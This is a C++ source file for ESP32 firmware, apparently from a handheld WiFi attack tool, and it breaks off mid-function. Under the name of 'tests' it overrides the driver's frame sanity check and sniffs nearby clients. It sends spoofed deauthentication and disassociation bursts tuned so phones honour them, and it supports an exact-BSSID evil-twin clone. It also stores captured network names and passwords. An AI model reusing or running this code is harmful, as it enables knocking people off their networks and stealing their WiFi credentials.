#include "wifi_tests.h"

#include <Arduino.h>
#include <WiFi.h>
#include <lwip/sockets.h>
#include <errno.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <atomic>
#include <functional>
#include <esp_mac.h>
#include <esp_idf_version.h>
#include <esp_netif.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <esp_wps.h>
#include "config.h"
#include "ui.h"

// esp_wifi refuses to transmit hand-built 802.11 frames unless this symbol
// reports that the frame passed a sanity check. Bruce and Marauder both
// override it; it lives in the WiFi library, so we provide the same stub.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2,
                                                int32_t arg3) {
  (void)arg;
  (void)arg2;
  (void)arg3;
  return 0;
}

// A clone writes the target BSSID onto the AP interface. Restore the factory
// softAP MAC before the next portal/control AP reuses the radio.
static void restoreFactoryApMac() {
  uint8_t cur[6] = {0}, factory[6] = {0};
  if (esp_read_mac(factory, ESP_MAC_WIFI_SOFTAP) != ESP_OK) return;
  if (esp_wifi_get_mac(WIFI_IF_AP, cur) != ESP_OK) return;
  if (memcmp(cur, factory, 6) == 0) return;
  WiFi.mode(WIFI_AP);
  delay(20);
  esp_wifi_stop();
  delay(40);
  esp_wifi_set_mac(WIFI_IF_AP, factory);
  esp_wifi_start();
  delay(40);
}

// Restore global WiFi flags to sane defaults before leaving a tool.
static void restoreWifiDefaults() {
  WiFi.setAutoReconnect(true);
  WiFi.setSleep(false);
}

// Bounded BOOT-release wait: a stuck/floating BOOT pin must never hang teardown.
static void waitBootRelease(uint32_t timeoutMs = 1500) {
  uint32_t start = millis();
  while (digitalRead(0) == LOW && (uint32_t)(millis() - start) < timeoutMs)
    delay(10);
}

// Highest legal 2.4 GHz channel for the active country. Hoppers always start
// at ch 1 and sweep 1..max, so only trust a country range anchored at 1;
// fall back to the conservative 1-11 default otherwise.
static uint8_t hopMaxChannel() {
  wifi_country_t cc = {};
  if (esp_wifi_get_country(&cc) == ESP_OK) {
    int lo = (int)cc.schan;
    int hi = lo + (int)cc.nchan - 1;
    if (lo == 1 && hi >= 1 && hi <= 13) return (uint8_t)hi;
  }
  return 11;
}

namespace {

// Screensaver helpers for module-owned loops. While the saver owns the
// panel, skip input/drawing but keep background radio work alive.
bool ssActive(UI &ui, uint32_t ms = 8) {
  if (!ui.screensaverTick()) return false;
  delay(ms);
  return true;
}

bool ssJustWoke(UI &ui) {
  if (!ui.screensaverJustWoke()) return false;
  ui.waitRelease(500);
  ui.touch().clearLatch();
  return true;
}

enum { SS_WAIT_BACK = 0, SS_WAIT_TAP = 1 };

template <typename F>
int ssWaitTapDraw(UI &ui, int &x, int &y, bool allowBoot, F redraw) {
  for (;;) {
    int tx = 0, ty = 0;
    if (ui.waitTap(tx, ty, allowBoot)) {
      x = tx;
      y = ty;
      return ui.isBack(tx, ty) ? SS_WAIT_BACK : SS_WAIT_TAP;
    }
    if (ui.screensaverJustWoke()) {
      ui.touch().clearLatch();
      redraw();
      continue;
    }
    return SS_WAIT_BACK;
  }
}

struct Net {
  String ssid;
  uint8_t bssid[6];
  uint8_t ch;
  int rssi;
  bool open;
  bool hidden;
};

void clip(char *s, size_t maxChars) {
  size_t len = strlen(s);
  if (len <= maxChars) return;
  if (maxChars < 4) {
    s[0] = 0;
    return;
  }
  s[maxChars - 3] = '.';
  s[maxChars - 2] = '.';
  s[maxChars - 1] = 0;
}

// Longest UTF-8 prefix that fits in maxBytes without splitting a glyph.
size_t utf8Trim(const char *s, size_t maxBytes) {
  size_t len = strlen(s);
  if (len <= maxBytes) return len;
  len = maxBytes;
  while (len > 0 && ((uint8_t)s[len] & 0xC0) == 0x80) len--;
  return len;
}

String htmlEscape(const String &in) {
  String out = in;
  out.replace("&", "&amp;");
  out.replace("<", "&lt;");
  out.replace(">", "&gt;");
  out.replace("\"", "&quot;");
  return out;
}

String jsonEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '"' || c == '\\') {
      out += '\\';
      out += c;
    } else if (c == '\n') {
      out += "\\n";
    } else if (c == '\r') {
      out += "\\r";
    } else if ((uint8_t)c < 0x20) {
      char b[7];
      snprintf(b, sizeof(b), "\\u%04x", (uint8_t)c);
      out += b;
    } else {
      out += c;
    }
  }
  return out;
}

// credstore lines are "ssid | pass". Escape '%', '|' and line breaks so none
// can appear inside a field; decode them on the way back out.
String credEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '%') out += "%25";
    else if (c == '|') out += "%7C";
    else if (c == '\n') out += "%0A";
    else if (c == '\r') out += "%0D";
    else out += c;
  }
  return out;
}

String credUnescape(const String &in) {
  String out;
  out.reserve(in.length());
  for (size_t i = 0; i < in.length(); i++) {
    if (in[i] == '%' && i + 2 < in.length()) {
      char a = in[i + 1], b = in[i + 2];
      if (a == '2' && b == '5') { out += '%'; i += 2; continue; }
      if (a == '7' && (b == 'C' || b == 'c')) { out += '|'; i += 2; continue; }
      if (a == '0' && (b == 'A' || b == 'a')) { out += '\n'; i += 2; continue; }
      if (a == '0' && (b == 'D' || b == 'd')) { out += '\r'; i += 2; continue; }
    }
    out += in[i];
  }
  return out;
}

// Split a raw credstore line into decoded fields.
bool credParseLine(const String &line, String &ssid, String &pass) {
  int sep = line.indexOf(" | ");
  if (sep < 0) {
    ssid = credUnescape(line);
    pass = "";
    return false;
  }
  ssid = credUnescape(line.substring(0, sep));
  pass = credUnescape(line.substring(sep + 3));
  return true;
}

bool saveCred(const String &ssid, const String &pass) {
  Preferences p;
  if (!p.begin("cydsavedLogins", false)) return false;
  String log = p.getString("log", "");
  log += credEscape(ssid);
  log += " | ";
  log += credEscape(pass);
  log += "\n";
  if (log.length() > 3500) {
    int cut = log.indexOf('\n', log.length() - 3000);
    log = cut >= 0 ? log.substring(cut + 1) : log.substring(log.length() - 3000);
  }
  bool ok = p.putString("log", log) == log.length();
  p.end();
  return ok;
}

int scanNets(Net *nets, int maxN, UI *ui = nullptr) {
  if (ui) ui->screensaverReset();
  for (int i = 0; i < maxN; i++) nets[i] = Net();
  WiFi.persistent(false);
  WiFi.setAutoReconnect(false);  // station reconnect aborts esp_wifi_scan_start
  esp_wifi_set_promiscuous(false);
  WiFi.disconnect(false, false);
  delay(60);
  int found = WIFI_SCAN_FAILED;
  for (int attempt = 0; attempt < 2 && found < 0; attempt++) {
    if (ui && ui->exitRequested()) {
      WiFi.scanDelete();
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      ui->waitRelease(400);
      return -1;
    }
    if (attempt > 0) {
      // Retry: full radio reset; scanDelete alone leaves WIFI_SCANNING_BIT set.
      esp_wifi_scan_stop();
      WiFi.scanDelete();
      WiFi.mode(WIFI_OFF);
      delay(150);
      WiFi.mode(WIFI_STA);
      delay(150);
      WiFi.disconnect(false, false);
    }
    WiFi.scanDelete();
    found = WiFi.scanNetworks(false, true);
    if (found < 0) {
      Serial.printf("[scanNets] blocking scan attempt %d failed (r=%d)\n",
                    attempt + 1, found);
      delay(100);
    }
  }
  if (found < 0) {
    Serial.printf("[scanNets] failed after retry (r=%d)\n", found);
    for (int i = 0; i < maxN; i++) nets[i] = Net();
    esp_wifi_scan_stop();
    WiFi.scanDelete();
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return 0;
  }
  if (ui && ui->exitRequested()) {
    WiFi.scanDelete();
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    ui->waitRelease(400);
    return -1;
  }

  int n = 0;
  for (int i = 0; i < found && n < maxN; i++) {
    String ssid = WiFi.SSID(i);
    nets[n].hidden = (ssid.length() == 0);
    nets[n].ssid = nets[n].hidden ? "(hidden)" : ssid;
    const uint8_t *b = WiFi.BSSID(i);
    if (b) {
      memcpy(nets[n].bssid, b, 6);
    } else {
      memset(nets[n].bssid, 0, 6);
    }
    nets[n].ch = (uint8_t)WiFi.channel(i);
    nets[n].rssi = WiFi.RSSI(i);
    nets[n].open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
    n++;
  }
  WiFi.scanDelete();
  restoreWifiDefaults();

  for (int i = 0; i < n; i++) {
    for (int j = i + 1; j < n; j++) {
      if (nets[j].rssi > nets[i].rssi) {
        Net tmp = nets[i];
        nets[i] = nets[j];
        nets[j] = tmp;
      }
    }
  }
  if (ui) {
    while (ssActive(*ui)) {}
    (void)ssJustWoke(*ui);
  }
  return n;
}

int selectNetwork(UI &ui, Net *nets, int n, const char *title) {
  ui.screensaverReset();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();
  const int top = HEADER_H + 4;
  const int rowH = 32;
  int visible = (H - top - FOOTER_H) / rowH;
  if (visible < 1) visible = 1;
  int first = 0;

  auto drawList = [&]() {
    t.fillScreen(C_BG);
    ui.header(title, true);

    for (int i = 0; i < visible && first + i < n; i++) {
      int idx = first + i;
      int y = top + i * rowH;
      uint16_t bg = (i & 1) ? C_PANEL : C_BG;
      t.fillRect(0, y, W, rowH - 1, bg);

      char right[24];
      snprintf(right, sizeof(right), "2.4G ch%u %d", nets[idx].ch, nets[idx].rssi);
      int rightMax = t.textWidth(right, 1);
      int ssidMax = W - 10 - rightMax - 10 - 6;
      if (ssidMax < 60) ssidMax = 60;

      char ssid[40];
      snprintf(ssid, sizeof(ssid), "%s%s", nets[idx].ssid.c_str(),
               nets[idx].open ? "" : " *");
      char fitted[40];
      ui.textFit(ssid, fitted, sizeof(fitted), ssidMax, 2);
      snprintf(ssid, sizeof(ssid), "%s", fitted);

      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_TEXT, bg);
      t.drawString(ssid, 10, y + 3, 2);

      t.setTextDatum(TR_DATUM);
      t.setTextColor(nets[idx].rssi > -65 ? C_GOOD : C_MUTED, bg);
      t.drawString(right, W - 10, y + 10, 1);
    }

    if (first > 0) {
      t.fillTriangle(W - 27, top + 10, W - 11, top + 10, W - 19, top, C_AMBER);
    }
    if (first + visible < n) {
      int y = top + visible * rowH - 12;
      t.fillTriangle(W - 27, y, W - 11, y, W - 19, y + 10, C_AMBER);
    }

    ui.footer("2.4G ONLY   < / BOOT = BACK   TAP = TARGET");
  };

  for (;;) {
    drawList();
    int x = 0, y = 0;
    int wr = ssWaitTapDraw(ui, x, y, true, drawList);
    if (wr != SS_WAIT_TAP) return -1;

    int listEnd = top + visible * rowH;
    bool arrowX = (x >= W - 32 && x <= W - 8);
    if (arrowX && y >= top && y < listEnd) {
      if (first > 0 && y <= top + 12) { first--; continue; }
      if (first + visible < n && y >= listEnd - 14) { first++; continue; }
    }

    if (y >= top && y < listEnd) {
      int idx = first + (y - top) / rowH;
      if (idx < n) return idx;
    }
  }
}

void drawTestFrame(UI &ui, const char *title, const String &ssid, int ch) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  t.fillScreen(C_BG);
  ui.header(title, true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("TARGET", 12, 42, 1);
  t.setTextColor(C_TEXT, C_BG);
  char buf[40];
  ui.textFit(ssid.c_str(), buf, sizeof(buf), W - 24, 2);
  t.drawString(buf, 12, 56, 2);
  t.setTextColor(C_MUTED, C_BG);
  snprintf(buf, sizeof(buf), "channel %d", ch);
  t.drawString(buf, 12, 78, 1);
}

// ---------------------------------------------------------------------------
// Client tracking + raw deauth engine
// ---------------------------------------------------------------------------
// A deauth is only honoured when it is addressed to a client that the AP
// actually knows about. The old code broadcast one frame with a locally
// administered source and no client address, so every phone ignored it.
// Sniff data/assoc frames, remember (client, AP, channel), then unicast real
// deauth + disassoc frames with the AP's own BSSID as the source.
portMUX_TYPE gSniffMux = portMUX_INITIALIZER_UNLOCKED;

struct ClientInfo {
  uint8_t mac[6];
  uint8_t ap[6];
  uint8_t ch;
  uint32_t seen;
  uint32_t first;
};

ClientInfo gClients[80];
volatile int gClientCount = 0;
volatile uint16_t gEapol = 0;
volatile uint32_t gTxOk = 0;
volatile uint32_t gTxFail = 0;
uint8_t gSniffAp[6];
uint8_t gJoinedMac[8][6];
volatile int gJoinedCount = 0;
uint8_t gCloneMac[6];
uint8_t gOwnApMac[6];   // our own AP BSSID: never learn/kick it as a target
std::atomic<bool> gAssocPending{false};
// Short per-MAC guard set by assoc/auth frames seen in the ISR. A phone that
// is mid-handshake toward the clone must not be kicked even before the
// softAP station list catches up (an exact-BSSID clone shares the target MAC,
// so its assoc frames look identical to the real AP's).
#define JOIN_GUARD_MAX 6
#define JOIN_GUARD_MS 600
uint8_t gGuardMac[JOIN_GUARD_MAX][6];
volatile uint32_t gGuardUntil[JOIN_GUARD_MAX];
volatile int gGuardCount = 0;

static inline IRAM_ATTR void noteJoinGuard(const uint8_t *mac, uint32_t now,
                                           uint32_t holdMs = JOIN_GUARD_MS) {
  if (mac[0] & 0x01) return;
  // Promiscuous RX runs in the WiFi task, not a hardware ISR; use the task
  // critical section so it matches the main-loop readers of gSniffMux.
  portENTER_CRITICAL(&gSniffMux);
  int slot = -1, oldest = 0;
  for (int i = 0; i < (int)gGuardCount; i++) {
    if (memcmp(gGuardMac[i], mac, 6) == 0) { slot = i; break; }
    if ((int32_t)(gGuardUntil[i] - gGuardUntil[oldest]) < 0) oldest = i;
  }
  if (slot < 0) {
    if (gGuardCount < JOIN_GUARD_MAX) slot = gGuardCount++;
    else slot = oldest;
  }
  memcpy(gGuardMac[slot], mac, 6);
  gGuardUntil[slot] = now + holdMs;
  portEXIT_CRITICAL(&gSniffMux);
}

static bool isGuardProtected(const uint8_t *mac) {
  uint32_t now = millis();
  bool hit = false;
  portENTER_CRITICAL(&gSniffMux);
  for (int i = 0; i < (int)gGuardCount; i++) {
    if ((int32_t)(gGuardUntil[i] - now) > 0 &&
        memcmp(gGuardMac[i], mac, 6) == 0) { hit = true; break; }
  }
  portEXIT_CRITICAL(&gSniffMux);
  return hit;
}

// Any phone mid-assoc/auth/EAPOL toward the exact-BSSID clone. Broadcast
// deauth must stay silent while true: the phone is not in the victim list yet
// but shares the target BSSID, so a broadcast would kick it out of the join.
static bool anyGuardActive() {
  uint32_t now = millis();
  bool hit = false;
  portENTER_CRITICAL(&gSniffMux);
  for (int i = 0; i < (int)gGuardCount; i++) {
    if ((int32_t)(gGuardUntil[i] - now) > 0) { hit = true; break; }
  }
  portEXIT_CRITICAL(&gSniffMux);
  return hit;
}

// Recent-join grace: the softAP STA list can transiently report 0 for a
// power-saving phone; keep its MAC protected for 1.2 s after it was last seen
// (not forever, so a phone that really left becomes kickable again).
#define JOIN_GRACE_MS 1200
uint8_t gRecentJoinMac[8][6];
volatile uint32_t gRecentJoinUntil[8] = {0};

static void cacheJoined(const wifi_sta_list_t &st) {
  portENTER_CRITICAL(&gSniffMux);
  int n = st.num;
  if (n > 8) n = 8;
  uint32_t now = millis();
  for (int i = 0; i < n; i++) {
    const uint8_t *m = st.sta[i].mac;
    memcpy(gJoinedMac[i], m, 6);
    int slot = -1;
    for (int j = 0; j < 8; j++) {
      if (gRecentJoinUntil[j] &&
          (int32_t)(gRecentJoinUntil[j] - now) > 0 &&
          memcmp(gRecentJoinMac[j], m, 6) == 0) { slot = j; break; }
      if (slot < 0 && gRecentJoinUntil[j] == 0) slot = j;
    }
    if (slot < 0) {
      slot = 0;
      for (int j = 1; j < 8; j++)
        if ((int32_t)(gRecentJoinUntil[j] - gRecentJoinUntil[slot]) < 0)
          slot = j;
    }
    memcpy(gRecentJoinMac[slot], m, 6);
    gRecentJoinUntil[slot] = now + JOIN_GRACE_MS;
  }
  gJoinedCount = n;
  portEXIT_CRITICAL(&gSniffMux);
}

static bool isJoined(const uint8_t *mac) {
  bool hit = false;
  portENTER_CRITICAL(&gSniffMux);
  for (int i = 0; i < gJoinedCount; i++)
    if (memcmp(gJoinedMac[i], mac, 6) == 0) { hit = true; break; }
  if (!hit) {
    uint32_t now = millis();
    for (int i = 0; i < 8; i++) {
      if (gRecentJoinUntil[i] && (int32_t)(gRecentJoinUntil[i] - now) > 0 &&
          memcmp(gRecentJoinMac[i], mac, 6) == 0) { hit = true; break; }
    }
  }
  portEXIT_CRITICAL(&gSniffMux);
  return hit;
}

static bool anyRecentJoined() {
  bool hit = false;
  portENTER_CRITICAL(&gSniffMux);
  uint32_t now = millis();
  for (int i = 0; i < 8; i++)
    if (gRecentJoinUntil[i] && (int32_t)(gRecentJoinUntil[i] - now) > 0) {
      hit = true;
      break;
    }
  portEXIT_CRITICAL(&gSniffMux);
  return hit;
}
struct ApEntry {
  uint8_t bssid[6];
  uint8_t ch;
};
#define MAX_APS 40
ApEntry gAps[MAX_APS];
volatile int gApCount = 0;
portMUX_TYPE gApMux = portMUX_INITIALIZER_UNLOCKED;

static inline IRAM_ATTR void learnAp(const uint8_t *bssid, uint8_t ch) {
  if (bssid[0] & 0x01) return;
  portENTER_CRITICAL(&gApMux);
  for (int i = 0; i < gApCount; i++) {
    if (memcmp(gAps[i].bssid, bssid, 6) == 0) {
      gAps[i].ch = ch;
      portEXIT_CRITICAL(&gApMux);
      return;
    }
  }
  if (gApCount < MAX_APS) {
    memcpy(gAps[gApCount].bssid, bssid, 6);
    gAps[gApCount].ch = ch;
    gApCount++;
  }
  portEXIT_CRITICAL(&gApMux);
}

volatile bool gSniffFilter = false;
volatile bool gLearnProbes = true;
volatile uint8_t gSniffCh = 6;

void IRAM_ATTR clientSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;

  uint8_t fc = f[0];
  uint8_t typ = (fc >> 2) & 3;
  const uint8_t *a1 = f + 4;
  const uint8_t *a2 = f + 10;
  const uint8_t *a3 = f + 16;
  const uint8_t *ap = nullptr;
  const uint8_t *cl = nullptr;

  // A client is already associated to the clone: skip the expensive victim
  // scan and beacon learning, but still guard assoc/auth toward our BSSID.
  bool joinedAny = false;
  portENTER_CRITICAL(&gSniffMux);
  joinedAny = gJoinedCount > 0;
  portEXIT_CRITICAL(&gSniffMux);
  if (joinedAny) {
    if (typ == 0 && gSniffFilter && gCloneMac[0]) {
      uint8_t st = (fc >> 4) & 0x0F;
      if ((st == 0 || st == 2 || st == 11) &&
          memcmp(a1, gCloneMac, 6) == 0 && !(a2[0] & 0x01)) {
        gAssocPending.store(true, std::memory_order_release);
        noteJoinGuard(a2, millis(), JOIN_GUARD_MS);
      }
    }
    return;
  }

  // ToDS/FromDS live in FC byte 1, not byte 0. Only distinguish a clone from
  // the real AP when their BSSIDs differ: in an exact-BSSID clone, assoc/auth/
  // EAPOL on the target BSSID is indistinguishable from the real AP's traffic.
  const bool cloneDistinct =
      gSniffFilter && memcmp(gCloneMac, gSniffAp, 6) != 0;

  if (typ == 2) {
    uint8_t ds = f[1] & 0x03;
    if (ds == 1) { ap = a1; cl = a2; }            // to DS: a1=BSSID, a2=SA
    else if (ds == 2) { ap = a2; cl = a1; }       // from DS: a2=BSSID, a1=DA
    else if (ds == 0) { ap = a3; cl = a2; }       // IBSS: a3=BSSID, a2=SA
    else {
      if (len < 30) return;
      ap = a1; cl = f + 24;                       // WDS: a4=SA
    }
    bool qos = (fc & 0x80) != 0;
    int hdr = 24 + (ds == 3 ? 6 : 0) + (qos ? 2 : 0);
    if (len >= hdr + 8) {
      const uint8_t *q = f + hdr;
      if (q[0] == 0xAA && q[1] == 0xAA && q[2] == 0x03 &&
          q[6] == 0x88 && q[7] == 0x8E) {
        if (gEapol < 60000) gEapol++;
        // EAPOL on our own clone BSSID: guard the client through the 4-way.
        // Only a distinct clone BSSID proves the frame is aimed at us. In an
        // exact-BSSID clone it could be a phone reconnecting to the real AP;
        // guarding those would keep broadcast deauth suppressed forever.
        if (cloneDistinct && gCloneMac[0] && memcmp(ap, gCloneMac, 6) == 0) {
          gAssocPending.store(true, std::memory_order_release);
          noteJoinGuard(cl, millis(), JOIN_GUARD_MS);
        }
      }
    }
  } else if (typ == 0) {
    uint8_t st = (fc >> 4) & 0x0F;
    if (gSniffFilter && (st == 0 || st == 2 || st == 11) &&
        memcmp(a1, gCloneMac, 6) == 0) {
      // Guard the associating STA for 600 ms even on an exact-BSSID clone:
      // the phone's assoc/auth shares the target BSSID, so it looks like real
      // AP traffic, but protecting just that STA lets it finish the join.
      if (!(a2[0] & 0x01)) {
        gAssocPending.store(true, std::memory_order_release);
        noteJoinGuard(a2, millis(), JOIN_GUARD_MS);
      }
      if (st == 11) return;
    }
    if (st == 8 || st == 5) {                     // beacon / probe response
      if (memcmp(a2, gOwnApMac, 6) != 0) {
        uint8_t bch = pkt->rx_ctrl.channel;
        if (bch < 1 || bch > 13) bch = gSniffCh;
        learnAp(a2, bch);
      }
      return;
    }
    if (st == 4) {                                // probe request: learn nearby clients
      if (!gLearnProbes) return;
      // Probes carry no BSSID; only attach them when filtered to a target AP,
      // never to a stale gSniffAp from an earlier run.
      if (!gSniffFilter) return;
      ap = gSniffAp;                              // assume it belongs to the target
      cl = a2;
    } else if (st == 0 || st == 2) {              // assoc / reassoc request
      ap = a1;
      cl = a2;
    } else {
      return;
    }
  } else {
    return;
  }

  if (cl[0] & 0x01) return;                       // multicast/broadcast client
  if (ap[0] & 0x01) return;
  if (gSniffFilter && memcmp(ap, gSniffAp, 6) != 0) return;

  uint8_t ch = pkt->rx_ctrl.channel;
  if (ch < 1 || ch > 13) ch = gSniffCh;
  portENTER_CRITICAL(&gSniffMux);
  uint32_t now = millis();
  for (int i = 0; i < gClientCount; i++) {
    if (memcmp(gClients[i].mac, cl, 6) == 0) {
      if (memcmp(gClients[i].ap, ap, 6) != 0) {
        memcpy(gClients[i].ap, ap, 6);
        gClients[i].ch = ch;
      }
      gClients[i].seen = now;
      portEXIT_CRITICAL(&gSniffMux);
      return;
    }
  }
  int slot = -1;
  if (gClientCount < 80) {
    slot = gClientCount++;
  } else {
    slot = 0;
    for (int i = 1; i < 80; i++)
      if (gClients[i].seen < gClients[slot].seen) slot = i;
  }
  ClientInfo &v = gClients[slot];
  memcpy(v.mac, cl, 6);
  memcpy(v.ap, ap, 6);
  v.ch = ch;
  v.seen = now;
  v.first = now;
  portEXIT_CRITICAL(&gSniffMux);
}

void setProbeLearning(bool on) { gLearnProbes = on; }

void startClientSniff(bool filter, const uint8_t *ap, uint8_t ch) {
  portENTER_CRITICAL(&gSniffMux);
  gClientCount = 0;
  gJoinedCount = 0;
  gGuardCount = 0;
  for (int i = 0; i < JOIN_GUARD_MAX; i++) gGuardUntil[i] = 0;
  for (int i = 0; i < 8; i++) gRecentJoinUntil[i] = 0;
  portEXIT_CRITICAL(&gSniffMux);
  gAssocPending.store(false, std::memory_order_release);
  gSniffFilter = filter;
  if (ap) memcpy(gSniffAp, ap, 6);
  gSniffCh = ch;
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(clientSniffer);
  esp_wifi_set_promiscuous(true);
}

void stopClientSniff() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  memset(gOwnApMac, 0, sizeof(gOwnApMac));
  memset(gCloneMac, 0, sizeof(gCloneMac));
  portENTER_CRITICAL(&gSniffMux);
  gClientCount = 0;
  gJoinedCount = 0;
  gGuardCount = 0;
  for (int i = 0; i < JOIN_GUARD_MAX; i++) gGuardUntil[i] = 0;
  for (int i = 0; i < 8; i++) gRecentJoinUntil[i] = 0;
  portEXIT_CRITICAL(&gSniffMux);
  gAssocPending.store(false, std::memory_order_release);
}

int copyClients(ClientInfo *out, int maxN) {
  portENTER_CRITICAL(&gSniffMux);
  uint32_t now = millis();
  int n = 0;
  for (int i = 0; i < gClientCount && n < maxN; i++) {
    if (now - gClients[i].seen > 15000) continue;   // stale: client gone or roamed
    out[n++] = gClients[i];
  }
  portEXIT_CRITICAL(&gSniffMux);
  return n;
}

int currentClientCount() {
  portENTER_CRITICAL(&gSniffMux);
  int n = gClientCount;
  portEXIT_CRITICAL(&gSniffMux);
  return n;
}

// Raw management TX. In APSTA the STA interface can reject frames while the
// softAP owns the radio, so fall back to the AP interface before giving up.
void carrierAp() {
  wifi_mode_t wm = WIFI_MODE_NULL;
  esp_wifi_get_mode(&wm);
  if (wm == WIFI_MODE_AP || wm == WIFI_MODE_APSTA) {
    if (esp_wifi_get_mac(WIFI_IF_AP, gOwnApMac) != ESP_OK)
      memset(gOwnApMac, 0, sizeof(gOwnApMac));
    return;
  }
  WiFi.mode(WIFI_AP);
  WiFi.softAP("_", nullptr, 1, 1, 1);
  delay(60);
  esp_wifi_set_ps(WIFI_PS_NONE);
  if (esp_wifi_get_mac(WIFI_IF_AP, gOwnApMac) != ESP_OK)
    memset(gOwnApMac, 0, sizeof(gOwnApMac));
}

bool rawTx(const uint8_t *f, int len) {
  // Low heap means lwIP/driver TX buffers are already strained; retrying
  // only stalls the portal loop and feeds the freeze.
  if (ESP.getFreeHeap() < 12000) {
    gTxFail++;
    return false;
  }
  // Pick the interface that actually owns the radio. In AP/APSTA the STA
  // interface can report success while silently dropping management frames,
  // which looked like "KICKING" on screen but never reached the client.
  wifi_mode_t wm = WIFI_MODE_NULL;
  esp_wifi_get_mode(&wm);
  bool apFirst = (wm == WIFI_MODE_AP || wm == WIFI_MODE_APSTA);

  auto tryTx = [&](wifi_interface_t ifx) -> bool {
    esp_err_t err = esp_wifi_80211_tx(ifx, f, len, true);
    // The driver returns ESP_ERR_NO_MEM when its small static TX pool is
    // full. Retry briefly (6 x 180 us) so one frame cannot stall the loop.
    for (uint8_t i = 0; err == ESP_ERR_NO_MEM && i < 6; i++) {
      delayMicroseconds(180);
      if ((i & 1) == 1) yield();
      err = esp_wifi_80211_tx(ifx, f, len, true);
    }
    return err == ESP_OK;
  };

  bool ok;
  if (apFirst) {
    ok = tryTx(WIFI_IF_AP);
    if (!ok) ok = tryTx(WIFI_IF_STA);
  } else {
    ok = tryTx(WIFI_IF_STA);
    if (!ok) ok = tryTx(WIFI_IF_AP);
  }
  // One frame, one outcome: interface fallback must not double-count skips.
  if (ok) gTxOk++; else gTxFail++;
  return ok;
}

// One burst is 3 repeats x 4 frames (deauth+disassoc, both directions).
constexpr uint32_t kDeauthFramesPerBurst = 12;

void sendDeauthBurst(const uint8_t *client, const uint8_t *ap, uint8_t ch,
                     uint16_t &seq) {
  if (ch) {
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    gSniffCh = ch;
  }

  // Bruce sends four directions per target: AP->STA deauth, AP->STA disassoc,
  // STA->AP deauth, STA->AP disassoc. iOS ignores reason 0x0F and friends;
  // cycle the three codes clients actually honour (class 3, unspecified,
  // auth expired).
  static const uint8_t reasons[3] = {0x07, 0x01, 0x02};
  static uint8_t reasonIdx = 0;
  uint8_t reason = reasons[reasonIdx++ % 3];

  uint8_t ap_to_sta[26] = {0xC0, 0x00};
  memcpy(ap_to_sta + 4, client, 6);
  memcpy(ap_to_sta + 10, ap, 6);
  memcpy(ap_to_sta + 16, ap, 6);

  uint8_t sta_to_ap[26] = {0xC0, 0x00};
  memcpy(sta_to_ap + 4, ap, 6);
  memcpy(sta_to_ap + 10, client, 6);
  memcpy(sta_to_ap + 16, ap, 6);

  auto stamp = [&](uint8_t *fr) {
    uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
    fr[22] = (uint8_t)(sc & 0xFF);
    fr[23] = (uint8_t)(sc >> 8);
    fr[24] = reason;
    fr[25] = 0;
  };

  for (int repeat = 0; repeat < 3; repeat++) {
    stamp(ap_to_sta);
    rawTx(ap_to_sta, sizeof(ap_to_sta));

    uint8_t dis_ap[26];
    memcpy(dis_ap, ap_to_sta, sizeof(dis_ap));
    dis_ap[0] = 0xA0;
    stamp(dis_ap);
    dis_ap[24] = 8;                  // disassoc: reason 8 (leaving BSS)
    rawTx(dis_ap, sizeof(dis_ap));

    stamp(sta_to_ap);
    rawTx(sta_to_ap, sizeof(sta_to_ap));

    uint8_t dis_sta[26];
    memcpy(dis_sta, sta_to_ap, sizeof(dis_sta));
    dis_sta[0] = 0xA0;
    stamp(dis_sta);
    dis_sta[24] = 8;                 // disassoc: reason 8 (leaving BSS)
    rawTx(dis_sta, sizeof(dis_sta));
  }
}

uint32_t deauthClients(uint16_t &seq, UI *ui = nullptr,
                        bool *cancelled = nullptr) {
  static ClientInfo snap[80];   // single-threaded: keep ~2 KB off the loop stack
  int n = copyClients(snap, 80);
  uint32_t sent = 0;
  static int cursor = 0;   // rotates so >32 clients all get a turn
  if (n <= 0) { cursor = 0; return 0; }
  if (cursor >= n) cursor = 0;
  uint8_t tunedCh = 0;
  for (int k = 0; k < n; k++) {
    int i = (cursor + k) % n;
    if (snap[i].ch < 1 || snap[i].ch > 13) continue;
    if (digitalRead(0) == LOW || (ui && ui->exitRequested(true))) {
      if (cancelled) *cancelled = true;
      return sent;
    }
    if (snap[i].ch != tunedCh) {
      tunedCh = snap[i].ch;
      esp_wifi_set_channel(tunedCh, WIFI_SECOND_CHAN_NONE);
      gSniffCh = tunedCh;
      delayMicroseconds(3000);
    }
    sendDeauthBurst(snap[i].mac, snap[i].ap, 0, seq);
    sent++;
    cursor = (i + 1) % n;
    if ((sent & 3) == 0) yield();
    if (sent >= 32) return sent;
  }
  return sent;
}

// Unicast deauth to the clients learned for one BSSID. The softAP is already
// parked on the target channel, so nothing is retuned and the guest that is
// joining is never disturbed.
uint32_t kickLearned(uint16_t &seq, const uint8_t *ap, int budget,
